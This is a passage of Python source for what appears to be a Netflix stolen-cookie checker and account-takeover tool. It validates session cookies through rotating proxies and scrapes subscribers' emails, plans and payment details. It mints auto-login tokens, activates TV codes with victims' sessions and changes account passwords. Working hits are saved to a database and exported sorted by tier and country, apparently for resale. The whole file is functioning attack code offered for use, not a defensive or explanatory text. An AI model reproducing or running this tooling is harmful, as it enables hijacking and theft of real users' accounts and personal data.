            "x-netflix.app-version": "15.48.1", "x-netflix.idiom": "phone",
            "x-netflix.os.version": "15.8.5", "x-netflix.device.model": "iPhone8,1",
        }
        r = s.get(NFT_URL_IOS, params=params, headers=headers,
                  timeout=15, verify=False, proxies=proxies)
        if r.status_code == 200:
            token = r.json().get("value", {}).get("account", {}).get("token", {}).get("default", {}).get("token")
            if token:
                return {"success": True, "token": token,
                        "pc_url": f"https://www.netflix.com/account?nftoken={token}",
                        "mobile_url": f"https://www.netflix.com/unsupported?nftoken={token}"}
    except Exception:
        pass
    return {"success": False, "error": "iOS endpoint failed"}


def generate_nftoken_android(cookies: dict, proxy: Optional[str] = None) -> dict:
    if not cookies.get("NetflixId"):
        return {"success": False, "error": "NetflixId missing"}
    proxies = parse_proxy(proxy) if proxy else None
    try:
        s = requests.Session()
        s.trust_env = False
        for k, v in cookies.items():
            s.cookies.set(k, v, domain=".netflix.com", path="/")
        payload = {
            "operationName": "CreateAutoLoginToken",
            "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
            "extensions": {"persistedQuery": {"version": 102,
                                              "id": "76e97129-f4b5-41a0-a73c-12e674896849"}},
        }
        headers = {"User-Agent": "com.netflix.mediaclient/63884 (Linux; U; Android 13)",
                   "Accept": "application/json"}
        r = s.post(NFT_URL_ANDROID, json=payload, headers=headers,
                   timeout=10, verify=False, proxies=proxies)
        if r.status_code == 200:
            token = r.json().get("data", {}).get("createAutoLoginToken")
            if token:
                return {"success": True, "token": token,
                        "pc_url": f"https://www.netflix.com/account?nftoken={token}",
                        "mobile_url": f"https://www.netflix.com/unsupported?nftoken={token}"}
    except Exception:
        pass
    return {"success": False, "error": "Android endpoint failed"}


def generate_nftoken(cookies: dict, proxy: Optional[str] = None) -> dict:
    res = generate_nftoken_ios(cookies, proxy)
    if res.get("success"):
        return res
    res = generate_nftoken_android(cookies, proxy)
    if res.get("success"):
        return res
    return {"success": False, "error": "Token endpoints failed",
            "pc_url": "https://www.netflix.com/login",
            "mobile_url": "https://www.netflix.com/login"}


# ===== Main checker =====
def check_cookie_logic(cookie_text: str, proxy: Optional[str] = None) -> CheckResult:
    cookie_text = cookie_text.strip()
    combo = parse_combo_line(cookie_text)
    if combo:
        cookies = combo.pop("cookies")
        file_meta = combo
    else:
        file_meta = {}
        cookies = auto_parse_cookies(cookie_text)

    clean_cookie_str = format_clean_cookie(cookie_text)

    if not cookies:
        return CheckResult(status="INVALID", msg="No cookies found", cookie=clean_cookie_str)
    if not any(k in cookies for k in _SESSION_KEYS):
        return CheckResult(status="INVALID", msg="No session cookies", cookie=clean_cookie_str)

    proxies = parse_proxy(proxy) if proxy else None
    session = get_session()
    session.cookies.clear()
    for k, v in cookies.items():
        session.cookies.set(k, v, domain='.netflix.com', path='/')

    url = "https://www.netflix.com/account/membership"
    try:
        if HAS_CURL:
            r = session.get(url, timeout=(CONNECT_TIMEOUT, READ_TIMEOUT), proxies=proxies, verify=False)
        else:
            r = session.get(url, timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
                            allow_redirects=True, proxies=proxies, verify=False)
    except Exception as e:
        # Fallback to requests (especially helpful for certain SOCKS proxies)
        if HAS_CURL and proxies:
            try:
                rs = requests.Session()
                rs.trust_env = False
                rs.headers.update(BROWSER_HEADERS)
                for k, v in cookies.items():
                    rs.cookies.set(k, v, domain='.netflix.com', path='/')
                r = rs.get(url, timeout=(CONNECT_TIMEOUT, READ_TIMEOUT),
                           allow_redirects=True, proxies=proxies, verify=False)
                rs.close()
            except Exception as e2:
                return CheckResult(status="ERROR", msg=f"Network: {type(e2).__name__}",
                                   cookie=clean_cookie_str, proxy_used=proxy or "")
        else:
            return CheckResult(status="ERROR", msg=f"Network: {type(e).__name__}",
                               cookie=clean_cookie_str, proxy_used=proxy or "")

    if r.status_code in (403, 407, 429):
        return CheckResult(status="BLOCKED", msg=f"HTTP {r.status_code}",
                           cookie=clean_cookie_str, proxy_used=proxy or "")
    if r.status_code != 200:
        return CheckResult(status="ERROR", msg=f"HTTP {r.status_code}",
                           cookie=clean_cookie_str, proxy_used=proxy or "")
    if 'login' in r.url.lower():
        return CheckResult(status="EXPIRED", msg="Dead Cookie",
                           cookie=clean_cookie_str, proxy_used=proxy or "")

    html_text = r.text
    userinfo = _extract_userinfo(html_text)
    ms_status = (userinfo.get("membershipStatus") or "").upper()

    final_status = "HIT"
    if ms_status in ("FORMER_MEMBER", "NEVER_MEMBER", "VOLUNTARILY_CANCELLED", "CANCELLED"):
        final_status = "FREE"
    elif ms_status in ("ON_HOLD", "PAYMENT_HOLD", "PAYMENT_DUE", "SUSPENDED"):
        final_status = "ON_HOLD"

    plan_info = _extract_member_plan(html_text)
    growth_info = _extract_growth_account(html_text)
    growth_hold = _extract_growth_hold(html_text)
    pay_info = _extract_payment_info(html_text)

    plan_name = plan_info.get("plan_name") or growth_info.get("plan_name") or "UNKNOWN"
    quality = plan_info.get("quality") or "N/A"
    max_streams = plan_info.get("max_streams") or "N/A"

    if growth_info.get("canonical_plan"):
        canon = growth_info["canonical_plan"]
        plan_name = canon["name"]
        quality = quality or canon["quality"]
        max_streams = max_streams or str(canon["streams"])
    else:
        pl = plan_name.lower()
        for k, v in PLAN_MAP.items():
            if k in pl:
                plan_name = v["name"]
                break

    extra_members = plan_info.get("num_extra_members", 0)

    is_4k = "4K" in quality or "UHD" in quality or "PREMIUM" in plan_name.upper()
    has_extra = extra_members > 0
    if is_4k:
        tier = "ULTRA_PREMIUM" if has_extra else "PREMIUM"
    elif "STANDARD" in plan_name.upper() or "1080" in quality:
        tier = "STANDARD"
    else:
        tier = "BASIC"

    is_on_hold = plan_info.get("is_on_hold") or growth_hold.get("is_on_hold")
    if is_on_hold and final_status == "HIT":
        final_status = "ON_HOLD"

    email = userinfo.get("emailAddress") or file_meta.get("email") or "Hidden"
    cc = (userinfo.get("countryOfSignup") or file_meta.get("country") or "XX").upper()
    country_full = COUNTRY_NAMES.get(cc, cc)
    since = userinfo.get("memberSince") or growth_info.get("member_since") or "Unknown"
    nextbill = plan_info.get("next_billing") or growth_info.get("next_billing") or "Unknown"
    price = plan_info.get("price") or "Unknown"

    pnames, pcount = _extract_profiles_list(html_text)
    profile_name = pnames[0] if pnames else (userinfo.get("profileName") or userinfo.get("firstName") or "N/A")

    verified = "false"
    v_raw = userinfo.get("isEmailVerified", userinfo.get("emailVerified"))
    if v_raw is not None:
        verified = "true" if str(v_raw).lower() in ("true", "1", "yes") else "false"
    else:
        m_v = re.search(r'"emailVerified"\s*:\s*(true|false)', html_text)
        if m_v:
            verified = m_v.group(1)

    nft_res = generate_nftoken(cookies, proxy)
    if not nft_res.get("success"):
        m_tok = re.search(r'"nftoken"\s*:\s*"([^"]+)"', html_text)
        if not m_tok:
            m_tok = re.search(r'[?&]nftoken=([A-Za-z0-9_\-\.]+)', html_text)
        if m_tok:
            tok_val = m_tok.group(1)
            nft_res = {"success": True, "token": tok_val,
                       "pc_url": f"https://www.netflix.com/account?nftoken={tok_val}",
                       "mobile_url": f"https://www.netflix.com/unsupported?nftoken={tok_val}"}
    login_url = nft_res.get("pc_url") if nft_res.get("pc_url") else "https://www.netflix.com/login"

    return CheckResult(
        status=final_status, msg=final_status, email=email, plan=plan_name, tier=tier,
        country_code=cc, country_name=country_full, next_billing=nextbill, price=price,
        card_display=pay_info.get("payment", "N/A"), profiles=pcount,
        profile_names=", ".join(pnames), member_since=since,
        video_quality=quality, screens=max_streams,
        member_status=ms_status or "CURRENT_MEMBER", login_url=login_url,
        nftoken=nft_res.get("token", "N/A"), cookie=clean_cookie_str,
        proxy_used=proxy or "", attempts=1, extra_members=extra_members, issues=[],
        verified=verified, profile_name=profile_name,
    )


def check_with_retry(cookie_text: str, proxy_pool: ProxyPool,
                     retry_count: int, stop_flag: threading.Event) -> CheckResult:
    last = CheckResult(status="ERROR", msg="Exhausted retries",
                       cookie=format_clean_cookie(cookie_text))
    for attempt in range(1, retry_count + 1):
        if stop_flag.is_set():
            break
        proxy = proxy_pool.get() if proxy_pool.has else None
        try:
            result = check_cookie_logic(cookie_text, proxy=proxy)
        except Exception as e:
            result = CheckResult(status="ERROR", msg=str(e),
                                 cookie=format_clean_cookie(cookie_text))
        result.attempts = attempt
        if result.status in ('HIT', 'ON_HOLD', 'FREE', 'EXPIRED', 'INVALID'):
            return result
        if result.status == 'BLOCKED':
            if proxy:
                proxy_pool.kill(proxy)
            continue
        if result.status == 'ERROR':
            if proxy:
                proxy_pool.mark_failed(proxy)
            continue
        last = result
    return last


# ===== TV activation =====
def tv_activate(cookies_list, code, proxy_pool=None, stop_flag=None, progress_cb=None):
    code = re.sub(r'\D', '', (code or "").strip())[:12]
    if not code:
        return False, "TV code must contain numbers.", None

    last_error = "Unknown failure"

    for i, (email, cookie) in enumerate(cookies_list):
        if stop_flag and stop_flag.is_set():
            return False, "Stopped by user.", None
        if progress_cb:
            try:
                progress_cb(i, len(cookies_list), email)
            except Exception:
                pass

        cookies = auto_parse_cookies(cookie)
        if not cookies:
            continue

        proxy = proxy_pool.get() if (proxy_pool and proxy_pool.has) else None
        proxies = parse_proxy(proxy) if proxy else None

        try:
            s = requests.Session()
            s.trust_env = False
            s.headers.update(BROWSER_HEADERS)
            if proxies:
                s.proxies = proxies
            for k, v in cookies.items():
                s.cookies.set(k, v, domain=".netflix.com", path="/")

            csrf = ""
            try:
                r = s.get("https://www.netflix.com/account/tv/activate", timeout=15, verify=False)
                if r.status_code == 200:
                    for pat in (
                        r'<meta\s+name="csrf-token"\s+content="([^"]+)"',
                        r'"csrfToken"\s*:\s*"([^"]+)"',
                        r'"csrf"\s*:\s*\{\s*"value"\s*:\s*"([^"]+)"',
                        r'name="csrf"\s+value="([^"]+)"',
                    ):
                        m = re.search(pat, r.text, re.IGNORECASE)
                        if m:
                            csrf = m.group(1)
                            break
            except Exception:
                pass

            common_headers = {
                "X-Requested-With": "XMLHttpRequest",
                "Referer": "https://www.netflix.com/account/tv/activate",
                "Origin": "https://www.netflix.com",
                "Accept": "application/json, text/javascript, */*; q=0.01",
            }

            attempts = [
                ("https://www.netflix.com/account/tv/activate",
                 {"code": code, "tvCode": code, "csrf": csrf}, "form"),
                ("https://www.netflix.com/tv8",
                 {"code": code, "csrf": csrf}, "form"),
                ("https://www.netflix.com/account/tv/activate",
                 {"code": code, "tvCode": code}, "json"),
            ]

            cookie_blocked = False
            for url, payload, mode in attempts:
                try:
                    if mode == "json":
                        r = s.post(url, json=payload, headers=common_headers, timeout=15, verify=False)
                    else:
                        r = s.post(url, data=payload, headers=common_headers, timeout=15, verify=False)
                    txt = r.text.lower()

                    if any(p in txt for p in (
                        '"success":true', '"isactivated":true',
                        '"activated":true', 'successfully activated',
                        'tv code has been', 'code has been activated',
                        'you can now stream',
                    )):
                        if 'invalid' not in txt and 'expired' not in txt and '"error"' not in txt[:300]:
                            return True, f"TV Code {code} activated with {email}!", email

                    if any(k in txt for k in ('invalid', 'expired', 'not found', 'incorrect')):
                        last_error = "Invalid or expired TV code"
                        break

                    if any(k in txt for k in ('sign in', 'login required', 'unauthorized', 'must be logged in')):
                        last_error = "Cookie lacks TV activation permission"
                        cookie_blocked = True
                        break

                    if r.status_code == 200:
                        snippet = re.sub(r'\s+', ' ', r.text[:200]).strip()
                        last_error = f"No success marker. Response: {snippet}"
                except Exception as e:
                    last_error = f"{type(e).__name__}: {e}"
                    continue

            if cookie_blocked:
                continue
        except Exception as e:
            last_error = f"{type(e).__name__}: {e}"
            if proxy and proxy_pool:
                proxy_pool.mark_failed(proxy)
            continue

    return False, f"TV activation failed → {last_error}", None


# ===== Password changer =====
def change_password(netflix_id, old_pw, new_pw, proxy=None):
    proxies = parse_proxy(proxy) if proxy else None
    try:
        s = requests.Session()
        s.trust_env = False
        s.headers.update(BROWSER_HEADERS)
        if proxies:
            s.proxies = proxies
        s.cookies.set("NetflixId", netflix_id, domain=".netflix.com", path="/")

        s.get("https://www.netflix.com/account/security", timeout=15, verify=False)
        payload = {"currentPassword": old_pw, "newPassword": new_pw}
        res = s.post("https://www.netflix.com/account/changePassword",
                     json=payload, timeout=15, verify=False)
        if res.status_code == 200:
            data = res.json()
            if data.get("success") or "success" in res.text.lower():
                return True, "Password changed successfully!"
            return False, data.get("error", "Unknown error (check old password)")
        return False, f"HTTP {res.status_code}: Old password might be wrong or API changed."
    except Exception as e:
        return False, f"Error: {e}"


# ===== DB =====
def init_db(db_path="netflix_hits.db"):
    conn = sqlite3.connect(db_path)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS hits
                 (email TEXT PRIMARY KEY, tier TEXT, country TEXT, plan TEXT,
                  price TEXT, login_url TEXT, cookie TEXT, timestamp TEXT)''')
    conn.commit()
    conn.close()


def save_hit_db(r: CheckResult, db_path="netflix_hits.db"):
    if r.status not in ("HIT", "ON_HOLD", "FREE"):
        return
    try:
        conn = sqlite3.connect(db_path)
        c = conn.cursor()
        c.execute('''INSERT OR REPLACE INTO hits VALUES (?,?,?,?,?,?,?,?)''',
                  (r.email, r.tier, r.country_code, r.plan, r.price, r.login_url,
                   r.cookie, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
    except Exception:
        pass


# ===== Export (matches screenshot structure) =====
def build_hits_zip(hits) -> io.BytesIO:
    zb = io.BytesIO()
    struct = defaultdict(lambda: defaultdict(list))
    for r in hits:
        tier = (r.tier or "OTHER").upper()
        cc = (r.country_code or "XX").upper()
        struct[tier][cc].append(r)

    with zipfile.ZipFile(zb, 'w', zipfile.ZIP_DEFLATED) as z:
        for tier, countries in sorted(struct.items()):
            for cc, group in sorted(countries.items()):
                blocks = []
                for r in group:
                    netscape = format_netscape_cookie(r.cookie)
                    extra_bool = "true" if r.extra_members else "false"
                    login_or_tok = r.nftoken if r.nftoken and r.nftoken != "N/A" else r.login_url
                    block = (
                        f"Email: {r.email}\n"
                        f"Plan: {r.plan}\n"
                        f"Status: {r.status}\n"
                        f"Cookie: {r.cookie}\n"
                        f"- Email: {r.email}\n"
                        f"- Verified: {getattr(r, 'verified', 'false')}\n"
                        f"- Profile: {getattr(r, 'profile_name', r.profile_names)}\n"
                        f"- Plan: {r.plan}\n"
                        f"- Next billing: {r.next_billing}\n"
                        f"- Extra members: {extra_bool}\n"
                        f"- Country: {r.country_code}\n"
                        f"- Payments: {r.card_display}\n"
                        f"- Cookies: {login_or_tok}\n\n"
                        f"{netscape}\n"
                    )
                    blocks.append(block)
                z.writestr(f"{tier}/{cc}.txt", "\n\n".join(blocks).encode('utf-8', 'replace'))
    zb.seek(0)
    return zb
